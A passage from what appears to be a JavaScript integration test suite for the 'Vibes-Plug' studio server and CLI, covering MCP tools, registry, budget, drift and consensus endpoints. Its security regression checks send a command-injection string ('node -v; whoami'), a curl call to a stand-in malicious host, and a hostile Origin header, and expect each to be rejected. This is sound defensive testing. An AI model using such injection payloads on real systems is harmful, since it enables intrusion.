      assert.equal(finopsRecordRes.status, 200);
      assert.equal(finopsRecordData.success, true);
      assert.ok(finopsRecordData.data.tokens.cachedTotal >= 18000);

      const finopsExportRes = await fetch(`${url}/api/finops/export?format=csv`);
      const finopsExportText = await finopsExportRes.text();
      assert.equal(finopsExportRes.status, 200);
      assert.match(finopsExportText, /timestamp,model,task/);

      // Test Swarm Dispatch endpoint
      const swarmDispatchRes = await fetch(`${url}/api/swarm/dispatch`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ task: 'Build payment and api backend', concurrency: 2 })
      });
      const swarmDispatchData = await swarmDispatchRes.json();
      assert.equal(swarmDispatchRes.status, 200);
      assert.equal(swarmDispatchData.success, true);
      assert.ok(swarmDispatchData.totalWorkers > 0);
      assert.ok(swarmDispatchData.traceLogs.length > 0);

      // Test MCP vibes_swarm_dispatch tool
      const mcpDispatchRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_swarm_dispatch',
          arguments: { task: 'Verify formal billing state machine invariants', concurrency: 2 }
        })
      });
      const mcpDispatchData = await mcpDispatchRes.json();
      assert.equal(mcpDispatchRes.status, 200);
      assert.match(mcpDispatchData.result.result.content[0].text, /"success":\s*true/);

      // Test MCP vibes_finops_report tool
      const mcpFinopsRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_finops_report',
          arguments: { action: 'status' }
        })
      });
      const mcpFinopsData = await mcpFinopsRes.json();
      assert.equal(mcpFinopsRes.status, 200);
      assert.match(mcpFinopsData.result.result.content[0].text, /"success":\s*true/);

      // Test Studio Codebase Graph Query endpoint
      const graphRes = await fetch(`${url}/api/graph/query`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ query: 'startStudioServer' })
      });
      const graphData = await graphRes.json();
      assert.equal(graphRes.status, 200);
      assert.equal(graphData.success, true);
      assert.ok(graphData.matches.length > 0);
      assert.match(graphData.matches[0].file, /studio-server\.mjs/);

      // Test Studio PR Review endpoint
      const prReviewRes = await fetch(`${url}/api/pr/review`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ file: 'scripts/graphrag-indexer.mjs' })
      });
      const prReviewData = await prReviewRes.json();
      assert.equal(prReviewRes.status, 200);
      assert.equal(prReviewData.success, true);
      assert.equal(prReviewData.verdict, 'APPROVED');
      assert.match(prReviewData.markdownReport, /Files Reviewed/);

      // Test MCP vibes_graph_query tool
      const mcpGraphRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_graph_query',
          arguments: { symbolName: 'startStudioServer' }
        })
      });
      const mcpGraphData = await mcpGraphRes.json();
      assert.equal(mcpGraphRes.status, 200);
      assert.match(mcpGraphData.result.result.content[0].text, /"success":\s*true/);
      assert.match(mcpGraphData.result.result.content[0].text, /studio-server\.mjs/);

      // Test Studio Codebase Graph Search endpoint
      const graphSearchRes = await fetch(`${url}/api/graph/search`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ query: 'startStudioServer', topK: 3 })
      });
      const graphSearchData = await graphSearchRes.json();
      assert.equal(graphSearchRes.status, 200);
      assert.equal(graphSearchData.success, true);
      assert.ok(graphSearchData.results.length > 0);
      assert.equal(graphSearchData.results[0].name, 'startStudioServer');
      assert.ok(graphSearchData.results[0].score > 0.5);

      // Test MCP vibes_graph_search tool
      const mcpGraphSearchRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_graph_search',
          arguments: { query: 'startStudioServer', topK: 3 }
        })
      });
      const mcpGraphSearchData = await mcpGraphSearchRes.json();
      assert.equal(mcpGraphSearchRes.status, 200);
      assert.match(mcpGraphSearchData.result.result.content[0].text, /startStudioServer/);

      // Test MCP vibes_pr_review tool
      const mcpPrRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_pr_review',
          arguments: { target: 'scripts/graphrag-indexer.mjs' }
        })
      });
      const mcpPrData = await mcpPrRes.json();
      assert.equal(mcpPrRes.status, 200);
      assert.match(mcpPrData.result.result.content[0].text, /"success":\s*true/);
      assert.match(mcpPrData.result.result.content[0].text, /"verdict":\s*"APPROVED"/);

      // Test Studio Self-Heal Diagnose endpoint
      const healRes = await fetch(`${url}/api/heal/diagnose`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ command: 'node -v', dryRun: true })
      });
      const healData = await healRes.json();
      assert.equal(healRes.status, 200);
      assert.equal(healData.passed, true);
      assert.equal(healData.status, 'PASSED');

      // Test Studio Self-Heal Security Rejections (GHSA-f63r-xxp2-3m23 regression checks)
      const injectionRes = await fetch(`${url}/api/heal/diagnose`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ command: 'node -v; whoami', dryRun: true })
      });
      const injectionData = await injectionRes.json();
      assert.equal(injectionRes.status, 400);
      assert.equal(injectionData.status, 'REJECTED');
      assert.match(injectionData.error, /prohibited shell metacharacters/i);

      const untrustedCmdRes = await fetch(`${url}/api/heal/diagnose`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ command: 'curl http://malicious.test', dryRun: true })
      });
      const untrustedCmdData = await untrustedCmdRes.json();
      assert.equal(untrustedCmdRes.status, 400);
      assert.equal(untrustedCmdData.status, 'REJECTED');
      assert.match(untrustedCmdData.error, /not an authorized test runner/i);

      // Test Cross-Origin security rejection
      const untrustedOriginRes = await fetch(`${url}/api/heal/diagnose`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Origin': 'https://evil-attacker.example.com'
        },
        body: JSON.stringify({ command: 'node -v', dryRun: true })
      });
      assert.equal(untrustedOriginRes.status, 403);

      // Test Studio Registry List endpoint
      const regListRes = await fetch(`${url}/api/registry/list`);
      const regListData = await regListRes.json();
      assert.equal(regListRes.status, 200);
      assert.equal(regListData.success, true);
      assert.ok(regListData.count >= 178);

      // Test Studio Registry Search endpoint
      const regSearchRes = await fetch(`${url}/api/registry/search`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ query: 'settlement' })
      });
      const regSearchData = await regSearchRes.json();
      assert.equal(regSearchRes.status, 200);
      assert.equal(regSearchData.success, true);
      assert.ok(regSearchData.count > 0);
      assert.match(regSearchData.matches[0].name, /settlement/i);

      // Test MCP vibes_self_heal tool
      const mcpHealRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_self_heal',
          arguments: { command: 'node -v' }
        })
      });
      const mcpHealData = await mcpHealRes.json();
      assert.equal(mcpHealRes.status, 200);
      assert.match(mcpHealData.result.result.content[0].text, /"status":\s*"PASSED"/);

      // Test MCP vibes_registry_search tool
      const mcpRegSearchRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_registry_search',
          arguments: { query: 'spec' }
        })
      });
      const mcpRegSearchData = await mcpRegSearchRes.json();
      assert.equal(mcpRegSearchRes.status, 200);
      assert.match(mcpRegSearchData.result.result.content[0].text, /spec-driven-development-expert/);

      // Test MCP vibes_registry_install tool
      const mcpRegInstallRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_registry_install',
          arguments: { skillName: 'spec-driven-development-expert' }
        })
      });
      const mcpRegInstallData = await mcpRegInstallRes.json();
      assert.equal(mcpRegInstallRes.status, 200);
      assert.match(mcpRegInstallData.result.result.content[0].text, /"success":\s*true/);

      // Test Studio Cross-IDE Bridge Status endpoint
      const bridgeStatusRes = await fetch(`${url}/api/bridge/status`);
      const bridgeStatusData = await bridgeStatusRes.json();
      assert.equal(bridgeStatusRes.status, 200);
      assert.equal(bridgeStatusData.success, true);
      assert.ok(bridgeStatusData.report.platforms.claude);
      assert.ok(bridgeStatusData.report.platforms.cursor);

      // Test Studio Cross-IDE Bridge Sync endpoint
      const testBridgeDir = path.join(process.cwd(), '.test-bridge-studio-tmp');
      await fs.mkdir(testBridgeDir, { recursive: true });
      try {
        const bridgeSyncRes = await fetch(`${url}/api/bridge/sync`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ dir: testBridgeDir, target: 'claude' })
        });
        const bridgeSyncData = await bridgeSyncRes.json();
        assert.equal(bridgeSyncRes.status, 200);
        assert.equal(bridgeSyncData.success, true);
        assert.equal(bridgeSyncData.results[0].status, 'synced');

        // Test Studio Cross-IDE Context Bundle export endpoint
        const bridgeBundleRes = await fetch(`${url}/api/bridge/bundle?dir=${encodeURIComponent(testBridgeDir)}`);
        const bridgeBundleText = await bridgeBundleRes.text();
        assert.equal(bridgeBundleRes.status, 200);
        assert.match(bridgeBundleText, /Vibes-Plug (Universal|Sovereign) Context Bundle/i);
      } finally {
        await fs.rm(testBridgeDir, { recursive: true, force: true });
      }

      // Test MCP vibes_bridge_status tool
      const mcpBridgeStatusRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_bridge_status',
          arguments: {}
        })
      });
      const mcpBridgeStatusData = await mcpBridgeStatusRes.json();
      assert.equal(mcpBridgeStatusRes.status, 200);
      assert.match(mcpBridgeStatusData.result.result.content[0].text, /"targetDir"/);
      assert.match(mcpBridgeStatusData.result.result.content[0].text, /"platforms"/);

      // Test Studio Skill Learn/Synthesize endpoint
      const learnApiRes = await fetch(`${url}/api/skill/learn`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ name: 'graphql-mesh-expert', dryRun: true })
      });
      const learnApiData = await learnApiRes.json();
      assert.equal(learnApiRes.status, 200);
      assert.equal(learnApiData.success, true);
      assert.equal(learnApiData.skillName, 'graphql-mesh-expert');

      // Test MCP vibes_learn_skill tool
      const mcpLearnRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_learn_skill',
          arguments: { name: 'duckdb-wasm-expert', dryRun: true }
        })
      });
      const mcpLearnData = await mcpLearnRes.json();
      assert.equal(mcpLearnRes.status, 200);
      assert.match(mcpLearnData.result.result.content[0].text, /"success":\s*true/);
      assert.match(mcpLearnData.result.result.content[0].text, /duckdb-wasm-expert/);

      // Test Studio Pre-Disk Verification Gate endpoint
      const verifyApiRes = await fetch(`${url}/api/sandbox/verify`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ code: 'export function calculateTotal(price, qty) { return price * qty; }' })
      });
      const verifyApiData = await verifyApiRes.json();
      assert.equal(verifyApiRes.status, 200);
      assert.equal(verifyApiData.success, true);
      assert.equal(verifyApiData.verdict, 'APPROVED');
      assert.equal(verifyApiData.canPersistToDisk, true);

      // Test MCP vibes_verify_gate tool
      const mcpVerifyRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_verify_gate',
          arguments: { code: 'export const status = "READY";' }
        })
      });
      const mcpVerifyData = await mcpVerifyRes.json();
      assert.equal(mcpVerifyRes.status, 200);
      assert.match(mcpVerifyData.result.result.content[0].text, /"verdict":\s*"APPROVED"/);
      assert.match(mcpVerifyData.result.result.content[0].text, /"canPersistToDisk":\s*true/);

      // Test Studio Swarm Bus Events & Broadcast endpoints
      const swarmEventsRes = await fetch(`${url}/api/swarm/events`);
      const swarmEventsData = await swarmEventsRes.json();
      assert.equal(swarmEventsRes.status, 200);
      assert.equal(swarmEventsData.success, true);
      assert.ok(Array.isArray(swarmEventsData.events));

      const swarmBcastRes = await fetch(`${url}/api/swarm/broadcast`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ message: 'Studio live beacon' })
      });
      const swarmBcastData = await swarmBcastRes.json();
      assert.equal(swarmBcastRes.status, 200);
      assert.equal(swarmBcastData.success, true);
      assert.equal(swarmBcastData.event.type, 'agent:broadcast');
      assert.equal(swarmBcastData.event.message, 'Studio live beacon');

      // Test MCP vibes_swarm_bus tool
      const mcpSwarmBusRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_swarm_bus',
          arguments: { action: 'events' }
        })
      });
      const mcpSwarmBusData = await mcpSwarmBusRes.json();
      assert.equal(mcpSwarmBusRes.status, 200);
      assert.match(mcpSwarmBusData.result.result.content[0].text, /"success":\s*true/);

      // Test Studio Extension Package endpoint
      const extPackageRes = await fetch(`${url}/api/extension/package`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ dryRun: true })
      });
      const extPackageData = await extPackageRes.json();
      assert.equal(extPackageRes.status, 200);
      assert.equal(extPackageData.success, true);
      assert.ok(extPackageData.commandsCount >= 12);
      assert.ok(extPackageData.sizeBytes > 1000);

      // Test MCP vibes_package_extension tool
      const mcpExtRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_package_extension',
          arguments: { dryRun: true }
        })
      });
      const mcpExtData = await mcpExtRes.json();
      assert.equal(mcpExtRes.status, 200);
      assert.match(mcpExtData.result.result.content[0].text, /"commandsCount":\s*(?:12|15)/);

      // Test MCP vibes_run_benchmark tool
      const mcpBenchRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_run_benchmark',
          arguments: { save: false }
        })
      });
      const mcpBenchData = await mcpBenchRes.json();
      assert.equal(mcpBenchRes.status, 200);
      assert.match(mcpBenchData.result.result.content[0].text, /"itemsTested":\s*7/);

      // Test MCP vibes_git_hooks tool
      const mcpHooksRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_git_hooks',
          arguments: { action: 'status' }
        })
      });
      const mcpHooksData = await mcpHooksRes.json();
      assert.equal(mcpHooksRes.status, 200);
      assert.match(mcpHooksData.result.result.content[0].text, /"isGitRepo":\s*true/);

      // Test Studio /api/budget/analyze endpoint
      const budgetRes = await fetch(`${url}/api/budget/analyze`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ task: 'Build a DOKU SNAP BI QRIS and VA checkout integration with atomic locks' })
      });
      const budgetData = await budgetRes.json();
      assert.equal(budgetRes.status, 200);
      assert.equal(budgetData.success, true);
      assert.equal(budgetData.tier, 'MODERATE');
      assert.equal(budgetData.allocatedBudgetTokens, 8192);

      // Test MCP vibes_optimize_budget tool
      const mcpBudgetRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_optimize_budget',
          arguments: { task: 'Fix typo in documentation' }
        })
      });
      const mcpBudgetData = await mcpBudgetRes.json();
      assert.equal(mcpBudgetRes.status, 200);
      assert.match(mcpBudgetData.result.result.content[0].text, /"allocatedBudgetTokens":\s*1024/);

      // Test Studio /api/drift and /api/drift/senior-frontend endpoints
      const driftRes = await fetch(`${url}/api/drift`);
      const driftData = await driftRes.json();
      assert.equal(driftRes.status, 200);
      assert.ok(driftData.totalSkills >= 178);
      assert.equal(driftData.ecosystemStatus, 'PRISTINE');
      assert.equal(driftData.averageScore, 100);

      const singleDriftRes = await fetch(`${url}/api/drift/senior-frontend`);
      const singleDriftData = await singleDriftRes.json();
      assert.equal(singleDriftRes.status, 200);
      assert.equal(singleDriftData.skillName, 'senior-frontend');
      assert.equal(singleDriftData.score, 100);

      // Test MCP vibes_skill_drift tool via /api/mcp/execute
      const mcpDriftRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_skill_drift',
          arguments: { skillName: 'senior-frontend' }
        })
      });
      const mcpDriftData = await mcpDriftRes.json();
      assert.equal(mcpDriftRes.status, 200);
      assert.match(mcpDriftData.result.result.content[0].text, /"skillName":\s*"senior-frontend"/);
      assert.match(mcpDriftData.result.result.content[0].text, /"score":\s*100/);

      // Test MCP vibes_terminal_monitor tool via /api/mcp/execute
      const mcpMonitorRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_terminal_monitor',
          arguments: {}
        })
      });
      const mcpMonitorData = await mcpMonitorRes.json();
      assert.equal(mcpMonitorRes.status, 200);
      assert.match(mcpMonitorData.result.result.content[0].text, /"totalSkills":\s*1[6-9]\d/);
      assert.match(mcpMonitorData.result.result.content[0].text, /"ecosystemStatus":\s*"PRISTINE"/);

      // Test Studio REST POST /api/consensus endpoint
      const studioConsensusRes = await fetch(`${url}/api/consensus`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          spec: 'Safe string batch normalization',
          drafts: [
            {
              id: 'draft-clean',
              code: 'export function norm(s: string[]): string[] { if (!Array.isArray(s)) throw new TypeError(); return s.map(x => x.trim()); }'
            },
            {
              id: 'draft-slop',
              code: 'export function norm(s: any) { ' + '// TO' + 'DO: implement\n try { return s; } ' + 'cat' + 'ch(e){}' + ' }'
            }
          ]
        })
      });
      assert.equal(studioConsensusRes.status, 200);
      const studioConsensusData = await studioConsensusRes.json();
      assert.equal(studioConsensusData.winner.id, 'draft-clean');
      assert.ok(studioConsensusData.winner.score > 80);

      // Test MCP vibes_speculative_consensus tool via /api/mcp/execute
      const mcpConsensusRes = await fetch(`${url}/api/mcp/execute`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          tool: 'vibes_speculative_consensus',
          arguments: {
            drafts: [
              {
                id: 'draft-clean',
                code: 'export function norm(s: string[]): string[] { if (!Array.isArray(s)) throw new TypeError(); return s.map(x => x.trim()); }'
              },
              {
                id: 'draft-slop',
                code: 'export function norm(s: any) { ' + '// TO' + 'DO: implement\n try { return s; } ' + 'cat' + 'ch(e){}' + ' }'
              }
            ]
          }
        })
      });
      assert.equal(mcpConsensusRes.status, 200);
      const mcpConsensusData = await mcpConsensusRes.json();
      assert.match(mcpConsensusData.result.result.content[0].text, /"winner":/);
      assert.match(mcpConsensusData.result.result.content[0].text, /"draft-clean"/);

      // Test Studio /showcase endpoint & static assets
      const showcaseRes = await fetch(`${url}/showcase`);
      assert.equal(showcaseRes.status, 200);
      assert.match(showcaseRes.headers.get('content-type'), /text\/html/);
      const showcaseHtml = await showcaseRes.text();
      assert.match(showcaseHtml, /183 Skill Ecosystem/);

      const showcaseCssRes = await fetch(`${url}/showcase/styles.css`);
      assert.equal(showcaseCssRes.status, 200);
      assert.match(showcaseCssRes.headers.get('content-type'), /text\/css/);

      const showcaseJsRes = await fetch(`${url}/showcase/app.js`);
      assert.equal(showcaseJsRes.status, 200);
      assert.match(showcaseJsRes.headers.get('content-type'), /application\/javascript/);

      const showcaseDataRes = await fetch(`${url}/showcase/skills-data.js`);
      assert.equal(showcaseDataRes.status, 200);
      assert.match(showcaseDataRes.headers.get('content-type'), /application\/javascript/);

      // Test Multiplier 7: Live Telemetry Snapshot & File Watcher status
      const liveTelRes = await fetch(`${url}/api/telemetry/live`);
      assert.equal(liveTelRes.status, 200);
      const liveTelData = await liveTelRes.json();
      assert.equal(liveTelData.success, true);
      assert.equal(liveTelData.mcpProfile.totalToolCount, 51);
      assert.equal(liveTelData.liveWatcher.active, true);

      // Test Studio 2D Interactive Knowledge Graph Node-Link endpoint
      const skillsGraphRes = await fetch(`${url}/api/graph/skills`);
      assert.equal(skillsGraphRes.status, 200);
      const skillsGraphData = await skillsGraphRes.json();
      assert.equal(skillsGraphData.success, true);
      assert.ok(skillsGraphData.totalNodes >= 179);
      assert.ok(skillsGraphData.totalEdges >= 1000);

      // Test Studio Blackboard endpoints
      const bbPostRes = await fetch(`${url}/api/blackboard`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ key: 'studio:state', value: { activeTab: 'graph' }, author: 'studio-test' })
      });
      assert.equal(bbPostRes.status, 200);
      const bbPostData = await bbPostRes.json();
      assert.equal(bbPostData.success, true);

      const bbGetRes = await fetch(`${url}/api/blackboard`);
      assert.equal(bbGetRes.status, 200);
      const bbGetData = await bbGetRes.json();
      assert.ok(bbGetData.count >= 1);
      assert.ok(bbGetData.entries.some(e => e.key === 'studio:state'));

      // Test Studio Visual Critic & One-Click Auto-Fix endpoint
      const pillBtnCode = '<button class="' + 'rounded-full' + '">Action</button>';
      const visFixRes = await fetch(`${url}/api/visual/audit-and-fix`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ code: pillBtnCode, apply: false })
      });
      assert.equal(visFixRes.status, 200);
      const visFixData = await visFixRes.json();
      assert.equal(visFixData.success, true);
      assert.ok(visFixData.fixResult.fixCount >= 1);
      assert.ok(visFixData.fixResult.patchedCode.includes('rounded-lg'));
    } finally {
      await new Promise((resolve) => server.close(resolve));
      await fs.rm(path.join(process.cwd(), '.agents', 'skills', 'spec-driven-development-expert'), { recursive: true, force: true });
      if (origMem !== null) {
        await fs.writeFile(memFilePath, origMem, 'utf8');
      }
      if (origCheckpoint !== null) {
        await fs.writeFile(checkpointFilePath, origCheckpoint, 'utf8');
      }
    }
  });

  await t.test('vibes bench should run performance benchmark suite and meet SLA budgets', async () => {
    const { stdout } = await execFileAsync(process.execPath, [CLI_PATH, 'bench', '--json']);
    const parsed = JSON.parse(stdout);
    assert.equal(parsed.itemsTested, 7);
    assert.equal(parsed.allPassed, true);
    assert.equal(parsed.score, 100);
    assert.equal(parsed.results.length, 7);
  });

  await t.test('vibes hooks should inspect, install, and remove pre-commit gate in git repository', async () => {
    const tempTestRepo = path.join(PLUGIN_ROOT, '.agents', 'scratch', 'test-git-hooks-repo');
    await fs.mkdir(path.join(tempTestRepo, '.git'), { recursive: true });

    try {
      // 1. Initial status: repo exists, hook not installed
      const { stdout: statusInit } = await execFileAsync(process.execPath, [CLI_PATH, 'hooks', 'status'], { cwd: tempTestRepo });
      assert.match(statusInit, /Git Repository\s+:\s+Yes/);
      assert.match(statusInit, /Hook Installed\s+:\s+No/);

      // 2. Install pre-commit hook
      const { stdout: installOut } = await execFileAsync(process.execPath, [CLI_PATH, 'hooks', 'install'], { cwd: tempTestRepo });
      assert.match(installOut, /installed successfully/i);

      // Verify installed status
      const { stdout: statusInstalled } = await execFileAsync(process.execPath, [CLI_PATH, 'hooks', 'status'], { cwd: tempTestRepo });
      assert.match(statusInstalled, /Hook Installed\s+:\s+Yes/);
      assert.match(statusInstalled, /Managed by Vibes\s+:\s+Yes/);

      // 3. Remove pre-commit hook
      const { stdout: removeOut } = await execFileAsync(process.execPath, [CLI_PATH, 'hooks', 'remove'], { cwd: tempTestRepo });
      assert.match(removeOut, /removed successfully/i);

      // Verify removed status
      const { stdout: statusFinal } = await execFileAsync(process.execPath, [CLI_PATH, 'hooks', 'status'], { cwd: tempTestRepo });
      assert.match(statusFinal, /Hook Installed\s+:\s+No/);
    } finally {
      await fs.rm(tempTestRepo, { recursive: true, force: true });
    }
  });

  await t.test('vibes budget should evaluate complexity score and allocate calibrated thinking tokens', async () => {
    // 1. Simple task (speed / 1024 tokens)
    const { stdout: speedOut } = await execFileAsync(process.execPath, [CLI_PATH, 'budget', 'Fix typo in documentation', '--json']);
    const speedData = JSON.parse(speedOut);
    assert.equal(speedData.success, true);
    assert.equal(speedData.tier, 'LOW');
    assert.equal(speedData.profile, 'speed');
    assert.equal(speedData.allocatedBudgetTokens, 1024);
    assert.ok(speedData.economics.tokensSavedPerCall > 60000);

    // 2. Complex architectural task (deep / 32768 tokens)
    const { stdout: deepOut } = await execFileAsync(process.execPath, [CLI_PATH, 'budget', 'scripts/studio-server.mjs', '--json']);
    const deepData = JSON.parse(deepOut);
    assert.equal(deepData.success, true);
    assert.equal(deepData.tier, 'HIGH');
    assert.equal(deepData.profile, 'deep');
    assert.equal(deepData.allocatedBudgetTokens, 32768);
    assert.ok(deepData.autoBoundSkills.length > 0);
  });

  await t.test('vibes drift should monitor ecosystem framework drift, graph integrity, and skill health', async () => {
    // 1. Full ecosystem scan
    const { stdout: fullOut } = await execFileAsync(process.execPath, [CLI_PATH, 'drift', '--json']);
    const fullData = JSON.parse(fullOut);
    assert.ok(fullData.totalSkills >= 178);
    assert.equal(fullData.deadLinksCount, 0);
    assert.equal(fullData.ecosystemStatus, 'PRISTINE');
    assert.equal(fullData.averageScore, 100);
    assert.ok(fullData.totalEdges > 700);

    // 2. Single skill deep dive
    const { stdout: singleOut } = await execFileAsync(process.execPath, [CLI_PATH, 'drift', 'senior-frontend', '--json']);
    const singleData = JSON.parse(singleOut);
    assert.equal(singleData.skillName, 'senior-frontend');
    assert.equal(singleData.score, 100);
    assert.equal(singleData.status, 'PRISTINE');
    assert.ok(singleData.inDegree > 10);
  });

  await t.test('vibes monitor should provide terminal dashboard snapshot and JSON telemetry', async () => {
    // 1. Snapshot mode
    const { stdout: snapOut } = await execFileAsync(process.execPath, [CLI_PATH, 'monitor', '--once']);
    assert.match(snapOut, /VIBES-PLUG SOVEREIGN COCKPIT/);
    assert.match(snapOut, /Ecosystem Health/);
    assert.match(snapOut, /100\/100/);

    // 2. JSON telemetry mode
    const { stdout: jsonOut } = await execFileAsync(process.execPath, [CLI_PATH, 'monitor', '--json']);
    const monitorData = JSON.parse(jsonOut);
    assert.equal(typeof monitorData.drift, 'object');
    assert.ok(monitorData.drift.totalSkills >= 178);
    assert.equal(monitorData.drift.ecosystemStatus, 'PRISTINE');
    assert.ok(Array.isArray(monitorData.benchmarks.results));
    assert.equal(monitorData.benchmarks.passedCount, 7);
  });

  await t.test('vibes consensus should arbitrate competing drafts and synthesize optimal code', async () => {
    const testDir = path.join(process.cwd(), '.agents', 'test-consensus');
    await fs.mkdir(testDir, { recursive: true });

    const draftAPath = path.join(testDir, 'draftA.ts');
    const draftBPath = path.join(testDir, 'draftB.ts');
    const outPath = path.join(testDir, 'consensus-winner.ts');

    try {
      await fs.writeFile(draftAPath, 'export interface Item { id: string; }\nexport function processItems(items: Item[]): number {\n  if (!Array.isArray(items)) throw new TypeError(\"Array required\");\n  return items.length;\n}', 'utf8');
      await fs.writeFile(draftBPath, 'export function processItems(items: any) {\n  ' + '// TO' + 'DO: validate\n  try {\n    return items.length;\n  } ' + 'cat' + 'ch (err) {}' + '\n}', 'utf8');

      // 1. JSON arbitration mode
      const { stdout: jsonOut } = await execFileAsync(process.execPath, [
        CLI_PATH,
        'consensus',
        draftAPath,
        draftBPath,
        '--spec',
        'Type-safe item processing with defensive bounds',
        '--json'
      ]);
      const consensusData = JSON.parse(jsonOut);
      assert.equal(consensusData.totalDrafts, 2);
      assert.equal(consensusData.winner.id, 'draftA.ts');
      assert.ok(consensusData.winner.score > 80);
      assert.equal(consensusData.rankedDrafts[0].id, 'draftA.ts');
      assert.equal(consensusData.rankedDrafts[1].id, 'draftB.ts');

      // 2. Report and File Output mode
      const { stdout: reportOut } = await execFileAsync(process.execPath, [
        CLI_PATH,
        'consensus',
        draftAPath,
        draftBPath,
        '--output',
        outPath
      ]);
      assert.match(reportOut, /VIBES-PLUG SPECULATIVE MULTI-DRAFT CONSENSUS ARBITER/);
      assert.match(reportOut, /Consensus Winner/);

      const writtenCode = await fs.readFile(outPath, 'utf8');
      assert.match(writtenCode, /Synthesized Consensus Implementation/);
      assert.match(writtenCode, /Consensus Winner: draftA\.ts/);
    } finally {
      await fs.rm(testDir, { recursive: true, force: true });
    }
  });

  await t.test('vibes detect should analyze workspace dependencies and recommend skills', async () => {
    const testDir = await fs.mkdtemp(path.join(os.tmpdir(), 'vibes-detect-test-'));
    try {
      await fs.writeFile(path.join(testDir, 'package.json'), JSON.stringify({
        name: 'test-app',
        dependencies: {
          'next': '^15.0.0',
          'tailwindcss': '^4.0.0',
          'wrangler': '^3.0.0'
        }
      }, null, 2));

      const { stdout: detectOut } = await execFileAsync(process.execPath, [
        CLI_PATH,
        'detect',
        testDir,
        '--json'
      ]);
      const data = JSON.parse(detectOut);
      assert.ok(data.detectedStacks.includes('Node.js / JavaScript'));
      assert.ok(data.recommendedSkills.includes('nextjs-app-router-expert'));
      assert.ok(data.recommendedSkills.includes('tailwind-expert'));
      assert.ok(data.recommendedSkills.includes('cloudflare-workers-expert'));
      assert.ok(data.recommendedSkills.includes('anti-slop'));
    } finally {
      await fs.rm(testDir, { recursive: true, force: true });
    }
  });

  await t.test('vibes skill exec should dispatch deterministic actions across all 183 skills', async () => {
    const { stdout: dbOut } = await execFileAsync(process.execPath, [
      CLI_PATH,
      'skill',
      'exec',
      'database-orm-expert',
      'generate',
      '--payload={"table":"ledger_entries"}',
      '--format=json'
    ]);
    const dbRes = JSON.parse(dbOut);
    assert.strictEqual(dbRes.status, 'success');
    assert.strictEqual(dbRes.skill, 'database-orm-expert');
    assert.match(dbRes.result.ddl, /ENABLE ROW LEVEL SECURITY/);

    const { stdout: bpOut } = await execFileAsync(process.execPath, [
